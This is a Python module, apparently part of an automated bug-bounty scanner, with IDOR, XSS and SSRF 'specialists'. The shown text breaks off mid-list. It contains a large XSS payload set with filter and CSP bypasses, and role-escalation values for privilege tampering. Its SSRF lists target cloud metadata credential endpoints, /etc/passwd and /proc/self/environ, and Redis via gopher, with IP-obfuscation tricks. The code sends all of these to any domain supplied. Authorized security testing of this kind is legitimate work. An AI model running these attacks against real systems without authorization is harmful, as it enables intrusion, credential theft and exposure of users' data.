"""
Bug Bounty Agent - Specialist Mode
Deep-dive specialists for IDOR, XSS, and SSRF.
Each specialist goes far beyond the standard scan with extended payloads,
bypass techniques, and thorough parameter coverage.

Usage:
    from modules.specialist import run_specialist
    result = await run_specialist(domain, "idor", endpoints, params, forms)
"""

import os as _os, sys as _sys
_os.environ.setdefault("PYTHONUTF8", "1")
if _sys.platform == "win32":
    try:
        _sys.stdout.reconfigure(encoding="utf-8", errors="replace")
        _sys.stderr.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass

import asyncio
import base64
import logging
import re
import urllib.parse

import httpx

from config import REQUEST_TIMEOUT, USER_AGENTS, MAX_CONCURRENT

logger = logging.getLogger(__name__)


# ═══════════════════════════════════════════════════════════════
# IDOR SPECIALIST
# ═══════════════════════════════════════════════════════════════

IDOR_PARAM_DATABASE = [
    "id", "user_id", "uid", "account", "account_id", "accountid",
    "order", "order_id", "orderid", "doc", "doc_id", "document_id",
    "file", "file_id", "profile", "profile_id", "ref", "reference",
    "token", "pid", "member_id", "customer_id", "invoice_id",
    "payment_id", "ticket_id", "message_id", "msg_id", "chat_id",
    "post_id", "comment_id", "item_id", "product_id", "project_id",
    "workspace_id", "team_id", "org_id", "organization_id",
    "report_id", "session_id", "subscription_id", "plan_id",
    "group_id", "folder_id", "resource_id", "asset_id", "record_id",
    "entry_id", "transaction_id", "booking_id", "reservation_id",
    "appointment_id", "note_id", "attachment_id", "media_id",
    "image_id", "video_id", "audio_id", "template_id", "version_id",
    "revision_id", "draft_id", "review_id", "feedback_id",
    "survey_id", "response_id", "answer_id", "question_id",
    "category_id", "tag_id", "label_id", "status_id", "priority_id",
    "role_id", "permission_id", "key_id", "secret_id", "api_key_id",
    "webhook_id", "integration_id", "connection_id", "device_id",
    "notification_id", "alert_id", "log_id", "event_id", "action_id",
]

# Vertical escalation role params
ROLE_PARAMS = ["role", "role_id", "admin", "is_admin", "privilege", "level",
               "access_level", "user_type", "account_type", "permissions",
               "group", "tier", "plan"]

# Role escalation test values
ROLE_ESCALATION_VALUES = {
    "role": ["admin", "administrator", "superadmin", "root", "manager", "moderator"],
    "role_id": ["1", "0", "999"],
    "admin": ["true", "1", "yes"],
    "is_admin": ["true", "1", "yes"],
    "privilege": ["admin", "root", "superuser"],
    "level": ["0", "1", "99", "admin"],
    "access_level": ["0", "1", "admin", "full"],
    "user_type": ["admin", "staff", "internal"],
    "account_type": ["admin", "premium", "enterprise"],
    "permissions": ["*", "all", "admin"],
    "group": ["admin", "administrators", "staff"],
    "tier": ["enterprise", "admin", "premium"],
    "plan": ["enterprise", "unlimited"],
}

# ID patterns to extract from responses
ID_PATTERNS = [
    (r'"(?:id|user_id|account_id|order_id|doc_id|file_id)"\s*:\s*(\d+)', "numeric"),
    (r'"(?:id|user_id|account_id)"\s*:\s*"([0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12})"', "uuid"),
    (r'"(?:id|token|ref)"\s*:\s*"([A-Za-z0-9+/=]{16,})"', "base64"),
    (r'/(?:users?|accounts?|orders?|docs?|files?|profiles?)/(\d+)', "path_numeric"),
    (r'/(?:users?|accounts?|orders?|docs?|files?|profiles?)/([0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12})', "path_uuid"),
]


async def _idor_specialist(domain: str, endpoints: list, params: list, forms: list) -> dict:
    """Deep IDOR specialist -- exhaustive object reference testing."""
    results = {"findings": [], "tested": 0, "ids_extracted": 0, "candidates": 0}
    sem = asyncio.Semaphore(MAX_CONCURRENT)
    base_url = f"https://{domain}"

    async with httpx.AsyncClient(verify=False, follow_redirects=True, timeout=REQUEST_TIMEOUT) as client:

        # Phase 1: Extract ALL IDs from every endpoint
        all_ids = {}  # endpoint -> list of {id_value, id_type, context}
        for ep in endpoints[:50]:
            try:
                async with sem:
                    resp = await client.get(ep, headers={"User-Agent": USER_AGENTS[0]}, timeout=10)
                    body = resp.content.decode("utf-8", errors="replace")
                    results["tested"] += 1

                    ep_ids = []
                    for pattern, id_type in ID_PATTERNS:
                        for match in re.finditer(pattern, body, re.I):
                            val = match.group(1)
                            ep_ids.append({"value": val, "type": id_type, "source": ep})
                            results["ids_extracted"] += 1

                    if ep_ids:
                        all_ids[ep] = ep_ids
            except Exception:
                pass

        # Phase 2: Horizontal access testing -- for every IDOR-candidate param, try swapping IDs
        idor_candidates = []
        for p in params:
            pname = p.get("param", p.get("name", "")).lower()
            if pname in IDOR_PARAM_DATABASE:
                idor_candidates.append(p)
        results["candidates"] = len(idor_candidates)

        # Also scan URL paths for ID segments
        for ep in endpoints[:80]:
            parsed = urllib.parse.urlparse(ep)
            parts = parsed.path.strip("/").split("/")
            for i, part in enumerate(parts):
                is_numeric = re.match(r'^\d+$', part)
                is_uuid = re.match(r'^[0-9a-f]{8}-[0-9a-f]{4}-', part, re.I)
                is_b64 = False
                if len(part) >= 16 and re.match(r'^[A-Za-z0-9+/=]+$', part):
                    try:
                        decoded = base64.b64decode(part + "==")
                        if len(decoded) >= 4:
                            is_b64 = True
                    except Exception:
                        pass

                if is_numeric or is_uuid or is_b64:
                    idor_candidates.append({
                        "url": ep,
                        "param": f"__path_{i}",
                        "path_index": i,
                        "original_value": part,
                        "id_type": "numeric" if is_numeric else ("uuid" if is_uuid else "base64"),
                    })

        # Test horizontal access
        horizontal_test_ids = {
            "numeric": ["1", "2", "0", "100", "9999", "999999"],
            "uuid": ["00000000-0000-0000-0000-000000000000",
                     "11111111-1111-1111-1111-111111111111",
                     "aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa"],
            "base64": [],  # Will be derived from extracted IDs
        }

        # Build base64 test values from extracted IDs
        for ep, ids in all_ids.items():
            for id_info in ids:
                if id_info["type"] == "base64" and id_info["value"] not in horizontal_test_ids["base64"]:
                    horizontal_test_ids["base64"].append(id_info["value"])
                    if len(horizontal_test_ids["base64"]) >= 5:
                        break

        for candidate in idor_candidates[:60]:
            async with sem:
                try:
                    url = candidate.get("url", "")
                    param = candidate.get("param", "")
                    original = candidate.get("original_value", candidate.get("value", "1"))
                    id_type = candidate.get("id_type", "numeric")

                    if not url:
                        continue

                    # Get baseline response
                    if param.startswith("__path_"):
                        baseline_resp = await client.get(url, headers={"User-Agent": USER_AGENTS[0]}, timeout=10)
                    else:
                        baseline_resp = await client.get(
                            f"{url}?{param}={urllib.parse.quote(str(original))}",
                            headers={"User-Agent": USER_AGENTS[0]}, timeout=10
                        )
                    results["tested"] += 1
                    baseline_body = baseline_resp.content.decode("utf-8", errors="replace")
                    baseline_size = len(baseline_body)
                    baseline_status = baseline_resp.status_code

                    if baseline_status not in (200, 201, 302):
                        continue

                    # Test with different IDs
                    test_values = horizontal_test_ids.get(id_type, horizontal_test_ids["numeric"])
                    for test_val in test_values:
                        if str(test_val) == str(original):
                            continue

                        if param.startswith("__path_"):
                            idx = candidate["path_index"]
                            parsed = urllib.parse.urlparse(url)
                            parts = parsed.path.strip("/").split("/")
                            if idx < len(parts):
                                parts[idx] = str(test_val)
                                new_path = "/" + "/".join(parts)
                                test_url = f"{parsed.scheme}://{parsed.netloc}{new_path}"
                            else:
                                continue
                        else:
                            test_url = f"{url}?{param}={urllib.parse.quote(str(test_val))}"

                        resp = await client.get(test_url, headers={"User-Agent": USER_AGENTS[0]}, timeout=10)
                        results["tested"] += 1
                        test_body = resp.content.decode("utf-8", errors="replace")
                        test_size = len(test_body)

                        size_diff = abs(test_size - baseline_size)

                        # IDOR detected: same status, different content, not error page
                        if resp.status_code == 200 and size_diff > 50 and test_size > 100:
                            body_lower = test_body.lower()
                            if not any(w in body_lower for w in ["not found", "error", "invalid", "unauthorized", "forbidden", "denied"]):
                                results["findings"].append({
                                    "type": "IDOR (Horizontal Access)",
                                    "severity": "high",
                                    "location": test_url,
                                    "evidence": (
                                        f"Changed {param} from '{original}' to '{test_val}' -> "
                                        f"different data returned ({size_diff}B diff). "
                                        f"Baseline: {baseline_size}B, Test: {test_size}B. "
                                        f"ID type: {id_type}. No auth check on object access."
                                    ),
                                    "payload": f"{param}={original} -> {param}={test_val}",
                                    "remediation": f"Implement authorization checks. Verify requesting user owns the object referenced by '{param}'.",
                                    "confidence": 80,
                                })
                                break
                except Exception:
                    pass

        # Phase 3: Vertical access testing -- try to escalate role/privilege
        for p in params:
            pname = p.get("param", p.get("name", "")).lower()
            if pname in ROLE_PARAMS:
                url = p.get("url", "")
                if not url:
                    continue

                test_values = ROLE_ESCALATION_VALUES.get(pname, ["admin", "1", "true"])

                for test_val in test_values:
                    try:
                        async with sem:
                            # Test via GET
                            test_url = f"{url}?{pname}={urllib.parse.quote(test_val)}"
                            resp = await client.get(test_url, headers={"User-Agent": USER_AGENTS[0]}, timeout=10)
                            results["tested"] += 1
                            body = resp.content.decode("utf-8", errors="replace").lower()

                            # Look for admin/privilege indicators in response
                            admin_indicators = ["admin panel", "dashboard", "manage users",
                                              "administration", "settings", "configuration",
                                              "superadmin", "full access", "all permissions"]
                            for indicator in admin_indicators:
                                if indicator in body and resp.status_code == 200:
                                    results["findings"].append({
                                        "type": "IDOR (Vertical Escalation)",
                                        "severity": "critical",
                                        "location": test_url,
                                        "evidence": (
                                            f"Setting '{pname}={test_val}' exposes admin content. "
                                            f"Found indicator: '{indicator}'. "
                                            f"Possible privilege escalation from user to admin."
                                        ),
                                        "payload": f"{pname}={test_val}",
                                        "remediation": "Never trust client-supplied role parameters. Enforce server-side role checks.",
                                        "confidence": 75,
                                    })
                                    break

                            # Test via POST too
                            resp2 = await client.post(url,
                                json={pname: test_val},
                                headers={"User-Agent": USER_AGENTS[0], "Content-Type": "application/json"},
                                timeout=10)
                            results["tested"] += 1
                            body2 = resp2.content.decode("utf-8", errors="replace").lower()
                            for indicator in admin_indicators:
                                if indicator in body2 and resp2.status_code in (200, 201):
                                    results["findings"].append({
                                        "type": "IDOR (Vertical Escalation via POST)",
                                        "severity": "critical",
                                        "location": url,
                                        "evidence": (
                                            f"POSTing '{pname}={test_val}' exposes admin content. "
                                            f"Found: '{indicator}'. Privilege escalation possible."
                                        ),
                                        "payload": f"POST {pname}={test_val}",
                                        "remediation": "Server-side role enforcement. Don't accept role params from client.",
                                        "confidence": 75,
                                    })
                                    break
                    except Exception:
                        pass

        # Phase 4: Test ALL API endpoints for direct object reference
        api_pattern = re.compile(r'/api/|/v[0-9]+/', re.I)
        api_endpoints = [ep for ep in endpoints if api_pattern.search(ep)]

        for ep in api_endpoints[:30]:
            async with sem:
                try:
                    # Try appending /1, /2, /0 to API endpoints
                    for test_id in ["1", "2", "0", "admin"]:
                        test_url = ep.rstrip("/") + "/" + test_id
                        resp = await client.get(test_url, headers={"User-Agent": USER_AGENTS[0]}, timeout=10)
                        results["tested"] += 1

                        if resp.status_code == 200:
                            body = resp.content.decode("utf-8", errors="replace")
                            if len(body) > 50:
                                body_lower = body.lower()
                                if not any(w in body_lower for w in ["not found", "error", "invalid", "<!doctype"]):
                                    # Check if it looks like user data
                                    data_indicators = ["email", "username", "name", "phone", "address",
                                                      "created_at", "updated_at", "password", "token"]
                                    hits = [ind for ind in data_indicators if ind in body_lower]
                                    if hits:
                                        results["findings"].append({
                                            "type": "IDOR (API Direct Object Access)",
                                            "severity": "high",
                                            "location": test_url,
                                            "evidence": (
                                                f"API endpoint exposes data for ID={test_id}. "
                                                f"Data fields found: {', '.join(hits[:5])}. "
                                                f"No authentication or authorization check."
                                            ),
                                            "payload": test_url,
                                            "remediation": "Add authentication and ownership verification to API endpoints.",
                                            "confidence": 80,
                                        })
                                        break
                except Exception:
                    pass

    return results


# ═══════════════════════════════════════════════════════════════
# XSS SPECIALIST
# ═══════════════════════════════════════════════════════════════

XSS_PAYLOADS_EXTENDED = [
    # Basic
    '<script>alert(1)</script>',
    '"><script>alert(1)</script>',
    "'-alert(1)-'",
    '<img src=x onerror=alert(1)>',
    '"><img src=x onerror=alert(1)>',
    # Event handlers
    '<svg onload=alert(1)>',
    '<body onload=alert(1)>',
    '<input onfocus=alert(1) autofocus>',
    '<marquee onstart=alert(1)>',
    '<details open ontoggle=alert(1)>',
    '<video src=x onerror=alert(1)>',
    '<audio src=x onerror=alert(1)>',
    '<object data="javascript:alert(1)">',
    '<iframe src="javascript:alert(1)">',
    '<embed src="javascript:alert(1)">',
    '<math><mtext><table><mglyph><svg><mtext><textarea><path id="</textarea><img onerror=alert(1) src>">',
    '<isindex action=javascript:alert(1) type=image>',
    # Attribute injection
    '" onmouseover="alert(1)',
    "' onmouseover='alert(1)",
    '" onfocus="alert(1)" autofocus="',
    '" onload="alert(1)',
    # Filter bypasses
    '<scr<script>ipt>alert(1)</scr</script>ipt>',
    '<SCRIPT>alert(1)</SCRIPT>',
    '<ScRiPt>alert(1)</ScRiPt>',
    '\\x3cscript\\x3ealert(1)\\x3c/script\\x3e',
    '<script>alert`1`</script>',
    '<script>alert&lpar;1&rpar;</script>',
    '<svg/onload=alert(1)>',
    '<svg\nonload=alert(1)>',
    '<svg\tonload=alert(1)>',
    '<svg\ronload=alert(1)>',
    # Encoding bypasses
    '&#60;script&#62;alert(1)&#60;/script&#62;',
    '&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;',
    '%3Cscript%3Ealert(1)%3C/script%3E',
    # JavaScript protocol
    'javascript:alert(1)',
    'javascript:alert(1)//',
    'java\tscript:alert(1)',
    'java\nscript:alert(1)',
    'jAvAsCrIpT:alert(1)',
    '&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)',
    # Template injection
    '{{7*7}}',
    '${7*7}',
    '#{7*7}',
    '<%= 7*7 %>',
    # DOM-based
    '#"><img src=x onerror=alert(1)>',
    '"><svg onload=alert(document.domain)>',
    # Polyglot payloads (work in multiple contexts)
    "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert() )//%%0telerik%%0Onethink//0x000telerik/telerik;",
    '"><img src=x onerror="&#0000106&#0000097&#0000118&#0000097&#0000115&#0000099&#0000114&#0000105&#0000112&#0000116&#0000058alert&#0000040document.domain&#0000041">',
    '--!><sVg/oNloAd=alert(1)>',
    '<img src=x:alert(alt) onerror=eval(src) alt=1>',
    '"><svg/onload=alert(String.fromCharCode(88,83,83))>',
    '<svg><animate onbegin=alert(1) attributeName=x dur=1s>',
    '<math><mtext><table><mglyph><svg><mtext><style><path id="</style><img onerror=alert(1) src>">',
    # Advanced filter bypass
    '<a href="j&Tab;a&Tab;v&Tab;a&Tab;s&Tab;c&Tab;r&Tab;i&Tab;p&Tab;t:alert(1)">click</a>',
    '<svg><use href="data:image/svg+xml,<svg id=x xmlns=http://www.w3.org/2000/svg><image href=1 onerror=alert(1) /></svg>#x">',
    # CSP bypass attempts
    '<script src="https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.6.0/angular.min.js"></script><div ng-app>{{constructor.constructor("alert(1)")()}}',
    '<base href="https://evil.com/">',
    # HTML injection (lower severity but still valid)
    '<h1>XSS</h1>',
    '<a href="https://evil.com">Click here</a>',
    # Event handler comprehensive
    '<div onpointerover=alert(1)>hover</div>',
    '<div onpointerenter=alert(1)>hover</div>',
    '<div onpointerdown=alert(1)>click</div>',
    '<div onpointerup=alert(1)>click</div>',
    '<div onanimationstart=alert(1) style="animation-name:x">',
    '<div ontransitionend=alert(1) style="transition:0s">',
    # String concatenation bypass
    "'+alert(1)+'",
    '"+alert(1)+"',
    "\\';alert(1)//",
    '\\";alert(1)//',
    # Data URI
    '<a href="data:text/html,<script>alert(1)</script>">click</a>',
    '<iframe src="data:text/html,<script>alert(1)</script>">',
    # Mutation XSS
    '<noscript><p title="</noscript><img src=x onerror=alert(1)>">',
    '<title><img src=x onerror=alert(1)>',
    '<style><img src=x onerror=alert(1)>',
    # Exotic tags
    '<x contenteditable onblur=alert(1)>lose focus</x>',
    '<x onclick=alert(1)>click me</x>',
    '<x tabindex=1 onfocus=alert(1)>focus</x>',
    '<x tabindex=1 onfocusin=alert(1)>focus</x>',
    '<xss id=x tabindex=1 onfocus=alert(1)></xss>',
    # More filter bypasses
    '<img src=1 onerror=alert(1)>',
    '<img/src=1/onerror=alert(1)>',
    '<img src=1 onerror\t=alert(1)>',
    '<img src=1 onerror\n=alert(1)>',
    '<img src=1 onerror\r\n=alert(1)>',
    '<img """><script>alert(1)</script>">',
    # Backtick variants
    '`-alert(1)-`',
    '<script>alert`document.cookie`</script>',
    # Expression bypass
    '<script>window["al"+"ert"](1)</script>',
    '<script>self["al"+"ert"](1)</script>',
    '<script>this["al"+"ert"](1)</script>',
    '<script>top["al"+"ert"](1)</script>',
    '<img src=x onerror=window.onerror=alert;throw+1>',
    # Short payloads
    '<svg onload=alert(1)>',
    '<b onmouseover=alert(1)>x</b>',
    '<p/onmouseover=alert(1)>x</p>',
    '"><h1>test',
    # Additional filter bypass payloads to hit 100+
    '<script>prompt(1)</script>',
    '<script>confirm(1)</script>',
    '<img src=x onerror=confirm(1)>',
    '<svg/onload=confirm(1)>',
    '<details/open/ontoggle=confirm(1)>',
    '<body/onload=confirm(1)>',
    '<input/autofocus/onfocus=confirm(1)>',
    '<select/onfocus=confirm(1) autofocus>',
    '<textarea/onfocus=confirm(1) autofocus>',
    '<keygen/onfocus=confirm(1) autofocus>',
    '<video/poster/onerror=confirm(1)>',
    '<brute contenteditable onblur=confirm(1)>lose</brute>',
]

# DOM sources and sinks for analysis
DOM_SOURCES = [
    "document.URL", "document.documentURI", "document.URLUnencoded",
    "document.baseURI", "document.cookie", "document.referrer",
    "location", "location.href", "location.search", "location.hash",
    "location.pathname", "window.name", "window.location",
    "history.pushState", "history.replaceState",
    "localStorage", "sessionStorage",
    "postMessage", "MessageEvent.data",
]

DOM_SINKS = [
    "eval(", "setTimeout(", "setInterval(", "Function(",
    "document.write(", "document.writeln(",
    "innerHTML", "outerHTML", "insertAdjacentHTML",
    "document.domain",
    "element.src", "element.href", "element.action",
    "jQuery.html(", "jQuery.append(", "jQuery.prepend(",
    "$.html(", "$.append(", "$.parseHTML(",
    "location.assign(", "location.replace(",
    "window.open(",
]


async def _xss_specialist(domain: str, endpoints: list, params: list, forms: list) -> dict:
    """Deep XSS specialist -- 100+ payloads, every parameter, DOM analysis."""
    results = {"findings": [], "tested": 0, "reflections_found": 0, "dom_issues": 0}
    sem = asyncio.Semaphore(MAX_CONCURRENT)
    base_url = f"https://{domain}"

    async with httpx.AsyncClient(verify=False, follow_redirects=True, timeout=REQUEST_TIMEOUT) as client:

        # Phase 1: Test EVERY parameter (not just top 15)
        all_params = params  # No limit

        for p in all_params[:100]:  # Safety cap at 100
            url = p.get("url", "")
            param = p.get("param", p.get("name", ""))
            if not url or not param:
                continue

            async with sem:
                # First check: is the parameter reflected at all?
                canary = f"xsscanary{id(p) % 99999}"
                try:
                    test_url = f"{url}?{param}={canary}"
                    resp = await client.get(test_url, timeout=10)
                    results["tested"] += 1
                    body = resp.content.decode("utf-8", errors="replace")

                    if canary not in body:
                        continue  # Not reflected, skip all payloads
                    results["reflections_found"] += 1

                    # Determine reflection context
                    context = "unknown"
                    canary_idx = body.find(canary)
                    if canary_idx >= 0:
                        before = body[max(0, canary_idx - 50):canary_idx]
                        after = body[canary_idx:canary_idx + len(canary) + 50]

                        if '<script' in before.lower():
                            context = "script"
                        elif 'value="' in before or "value='" in before:
                            context = "attribute"
                        elif '<' in before and '>' not in before[before.rfind('<'):]:
                            context = "tag"
                        else:
                            context = "html"

                    # Select payloads based on context
                    if context == "script":
                        priority_payloads = [p for p in XSS_PAYLOADS_EXTENDED if "alert" in p and "<script" not in p]
                    elif context == "attribute":
                        priority_payloads = [p for p in XSS_PAYLOADS_EXTENDED if "on" in p.lower() or '" ' in p]
                    else:
                        priority_payloads = XSS_PAYLOADS_EXTENDED

                    # Test payloads
                    found_xss = False
                    for payload in priority_payloads:
                        if found_xss:
                            break
                        try:
                            test_url2 = f"{url}?{param}={urllib.parse.quote(payload)}"
                            resp2 = await client.get(test_url2, timeout=10)
                            results["tested"] += 1
                            body2 = resp2.content.decode("utf-8", errors="replace")

                            # Check if payload is reflected unescaped
                            if payload in body2:
                                # Verify it's not in a safe context
                                idx = body2.find(payload)
                                surrounding = body2[max(0, idx - 100):idx + len(payload) + 100]

                                # Check for encoding/escaping
                                is_encoded = ("&lt;" in surrounding and "&gt;" in surrounding)
                                is_commented = ("<!--" in surrounding[:50])

                                if not is_encoded and not is_commented:
                                    severity = "high"
                                    if context == "script":
                                        severity = "critical"
                                    elif any(eh in payload for eh in ["onerror", "onload", "onfocus", "onmouseover"]):
                                        severity = "high"
                                    elif "<h1>" in payload or "<a " in payload:
                                        severity = "medium"  # HTML injection only

                                    results["findings"].append({
                                        "type": "XSS (Specialist Deep Scan)",
                                        "severity": severity,
                                        "location": test_url2,
                                        "evidence": (
                                            f"Payload reflected unescaped in {context} context. "
                                            f"Parameter: {param}. Payload: {payload[:60]}"
                                        ),
                                        "payload": payload,
                                        "remediation": "Implement context-aware output encoding. Use CSP headers.",
                                        "confidence": 85 if context != "unknown" else 70,
                                        "xss_context": context,
                                    })
                                    found_xss = True
                        except Exception:
                            pass

                except Exception:
                    pass

        # Phase 2: DOM source/sink analysis via JS file content
        js_urls = [ep for ep in endpoints if ep.endswith(".js") or ".js?" in ep][:30]

        for js_url in js_urls:
            async with sem:
                try:
                    resp = await client.get(js_url, timeout=15)
                    results["tested"] += 1
                    js_content = resp.content.decode("utf-8", errors="replace")

                    # Find source-to-sink flows
                    found_sources = []
                    found_sinks = []

                    for source in DOM_SOURCES:
                        if source in js_content:
                            found_sources.append(source)

                    for sink in DOM_SINKS:
                        if sink in js_content:
                            found_sinks.append(sink)

                    # If both sources and sinks exist, potential DOM XSS
                    if found_sources and found_sinks:
                        results["dom_issues"] += 1

                        # Look for direct source->sink patterns
                        dangerous_patterns = [
                            (r'document\.write\s*\(\s*(?:document\.URL|location|window\.name)', "document.write with user input"),
                            (r'innerHTML\s*=\s*(?:location|document\.URL|window\.name)', "innerHTML with user input"),
                            (r'eval\s*\(\s*(?:location|document\.URL|window\.name)', "eval with user input"),
                            (r'jQuery\.html\s*\(\s*(?:location|document\.URL)', "jQuery.html with user input"),
                            (r'\$\s*\(\s*(?:location|document\.URL|window\.name)', "jQuery selector with user input"),
                            (r'document\.write\s*\(.*location\.hash', "document.write with location.hash"),
                            (r'innerHTML\s*=.*location\.(?:hash|search)', "innerHTML with location data"),
                        ]

                        for pattern, desc in dangerous_patterns:
                            matches = re.findall(pattern, js_content)
                            if matches:
                                results["findings"].append({
                                    "type": "DOM XSS (Source-Sink Flow)",
                                    "severity": "high",
                                    "location": js_url,
                                    "evidence": (
                                        f"Dangerous pattern: {desc}. "
                                        f"Sources: {', '.join(found_sources[:3])}. "
                                        f"Sinks: {', '.join(found_sinks[:3])}."
                                    ),
                                    "payload": f"Pattern: {pattern[:60]}",
                                    "remediation": "Sanitize DOM inputs before passing to sinks. Use textContent instead of innerHTML.",
                                    "confidence": 70,
                                })

                except Exception:
                    pass

        # Phase 3: Test form inputs
        for form in forms[:20]:
            action = form.get("action", "")
            method = form.get("method", "GET").upper()
            inputs = form.get("inputs", [])

            if not action:
                continue

            for inp in inputs:
                inp_name = inp.get("name", "")
                if not inp_name:
                    continue

                # Use a subset of most effective payloads for forms
                form_payloads = XSS_PAYLOADS_EXTENDED[:20]

                for payload in form_payloads:
                    async with sem:
                        try:
                            if method == "GET":
                                resp = await client.get(
                                    f"{action}?{inp_name}={urllib.parse.quote(payload)}",
                                    timeout=10
                                )
                            else:
                                resp = await client.post(
                                    action,
                                    data={inp_name: payload},
                                    timeout=10
                                )
                            results["tested"] += 1
                            body = resp.content.decode("utf-8", errors="replace")

                            if payload in body:
                                is_encoded = "&lt;" in body[max(0, body.find(payload) - 20):body.find(payload) + len(payload) + 20]
                                if not is_encoded:
                                    results["findings"].append({
                                        "type": "XSS (Form Input)",
                                        "severity": "high",
                                        "location": action,
                                        "evidence": f"Form input '{inp_name}' reflects payload unescaped via {method}.",
                                        "payload": payload,
                                        "remediation": "Encode form input on output. Implement CSP.",
                                        "confidence": 80,
                                    })
                                    break  # One per input
                        except Exception:
                            pass

    return results


# ═══════════════════════════════════════════════════════════════
# SSRF SPECIALIST
# ═══════════════════════════════════════════════════════════════

CLOUD_METADATA_EXTENDED = {
    "aws": {
        "urls": [
            "http://169.254.169.254/latest/meta-data/",
            "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
            "http://169.254.169.254/latest/user-data",
            "http://169.254.169.254/latest/dynamic/instance-identity/document",
        ],
        "detect": ["ami-id", "instance-id", "security-credentials", "iam", "accountId"],
    },
    "gcp": {
        "urls": [
            "http://metadata.google.internal/computeMetadata/v1/",
            "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/",
            "http://metadata.google.internal/computeMetadata/v1/project/project-id",
            "http://metadata.google.internal/computeMetadata/v1/instance/hostname",
        ],
        "detect": ["project-id", "service-accounts", "instance", "computeMetadata"],
        "headers": {"Metadata-Flavor": "Google"},
    },
    "azure": {
        "urls": [
            "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
            "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/",
        ],
        "detect": ["compute", "vmId", "subscriptionId", "azEnvironment"],
        "headers": {"Metadata": "true"},
    },
    "digitalocean": {
        "urls": [
            "http://169.254.169.254/metadata/v1/",
            "http://169.254.169.254/metadata/v1/id",
            "http://169.254.169.254/metadata/v1/hostname",
        ],
        "detect": ["droplet_id", "hostname", "region"],
    },
    "alibaba": {
        "urls": [
            "http://100.100.100.200/latest/meta-data/",
            "http://100.100.100.200/latest/meta-data/instance-id",
            "http://100.100.100.200/latest/meta-data/ram/security-credentials/",
        ],
        "detect": ["instance-id", "ram", "security-credentials"],
    },
    "oracle": {
        "urls": [
            "http://169.254.169.254/opc/v1/instance/",
            "http://169.254.169.254/opc/v1/identity/",
        ],
        "detect": ["compartmentId", "tenancyId", "displayName"],
    },
}

INTERNAL_IP_RANGES = [
    # Loopback
    "http://127.0.0.1",
    "http://127.0.0.1:80",
    "http://127.0.0.1:443",
    "http://127.0.0.1:8080",
    "http://127.0.0.1:8443",
    "http://127.0.0.1:3000",
    "http://127.0.0.1:5000",
    "http://127.0.0.1:9090",
    # 10.x
    "http://10.0.0.1",
    "http://10.0.0.1:80",
    "http://10.0.0.1:8080",
    "http://10.10.10.10",
    # 172.16.x
    "http://172.16.0.1",
    "http://172.16.0.1:80",
    # 192.168.x
    "http://192.168.0.1",
    "http://192.168.1.1",
    "http://192.168.1.1:8080",
    # 169.254.x (link-local)
    "http://169.254.169.254",
    # Services
    "http://127.0.0.1:6379",      # Redis
    "http://127.0.0.1:27017",     # MongoDB
    "http://127.0.0.1:9200",      # Elasticsearch
    "http://127.0.0.1:5432",      # PostgreSQL
    "http://127.0.0.1:3306",      # MySQL
    "http://127.0.0.1:11211",     # Memcached
    "http://127.0.0.1:2181",      # ZooKeeper
    "http://127.0.0.1:8500",      # Consul
    "http://127.0.0.1:4040",      # Spark
]

URL_BYPASS_TECHNIQUES = [
    # Decimal IP for 127.0.0.1
    ("http://2130706433/", "decimal_ip"),
    ("http://2130706433:80/", "decimal_ip_port"),
    # Hex IP for 127.0.0.1
    ("http://0x7f000001/", "hex_ip"),
    ("http://0x7f.0x0.0x0.0x1/", "hex_dotted"),
    # Octal IP
    ("http://0177.0.0.1/", "octal_ip"),
    ("http://0177.0.0.01/", "octal_ip_2"),
    # Short forms
    ("http://127.1/", "short_form"),
    ("http://127.0.1/", "short_form_2"),
    ("http://0/", "zero_ip"),
    # IPv6
    ("http://[::1]/", "ipv6_loopback"),
    ("http://[::1]:80/", "ipv6_loopback_port"),
    ("http://[0:0:0:0:0:0:0:1]/", "ipv6_full"),
    ("http://[::ffff:127.0.0.1]/", "ipv6_mapped"),
    # DNS rebinding domains (point to 127.0.0.1)
    ("http://localtest.me/", "dns_rebind_localtest"),
    ("http://spoofed.burpcollaborator.net/", "dns_rebind_burp"),
    ("http://127.0.0.1.nip.io/", "dns_rebind_nip"),
    # URL encoding
    ("http://%31%32%37%2e%30%2e%30%2e%31/", "url_encoded"),
    # Double URL encoding
    ("http://%2531%2532%2537%252e%2530%252e%2530%252e%2531/", "double_url_encoded"),
    # @ trick (URL parser confusion)
    ("http://evil.com@127.0.0.1/", "at_trick"),
    ("http://127.0.0.1@evil.com/", "at_trick_reverse"),
    # Fragment trick
    ("http://127.0.0.1#@evil.com/", "fragment_trick"),
    # Backslash trick
    ("http://127.0.0.1\\@evil.com/", "backslash_trick"),
    # Mixed case
    ("hTTp://127.0.0.1/", "mixed_case"),
    # Redirect via URL shortener patterns
    ("http://127.0.0.1:80/", "explicit_port"),
    # Rare notations
    ("http://127.000.000.001/", "padded_zeros"),
    ("http://127.0.0.1./", "trailing_dot"),
]

PROTOCOL_SMUGGLING = [
    ("file:///etc/passwd", "file_etc_passwd"),
    ("file:///etc/hosts", "file_etc_hosts"),
    ("file:///c:/windows/win.ini", "file_win_ini"),
    ("file:///proc/self/environ", "file_proc_environ"),
    ("gopher://127.0.0.1:6379/_INFO\r\n", "gopher_redis"),
    ("gopher://127.0.0.1:11211/_stats\r\n", "gopher_memcached"),
    ("dict://127.0.0.1:6379/INFO", "dict_redis"),
    ("dict://127.0.0.1:11211/stats", "dict_memcached"),
    ("tftp://127.0.0.1/test", "tftp"),
    ("ldap://127.0.0.1/", "ldap"),
]

SSRF_PARAM_NAMES = [
    "url", "uri", "link", "href", "src", "source", "redirect", "redirect_url",
    "redirect_uri", "return", "return_url", "next", "target", "dest",
    "destination", "feed", "rss", "path", "file", "document", "page",
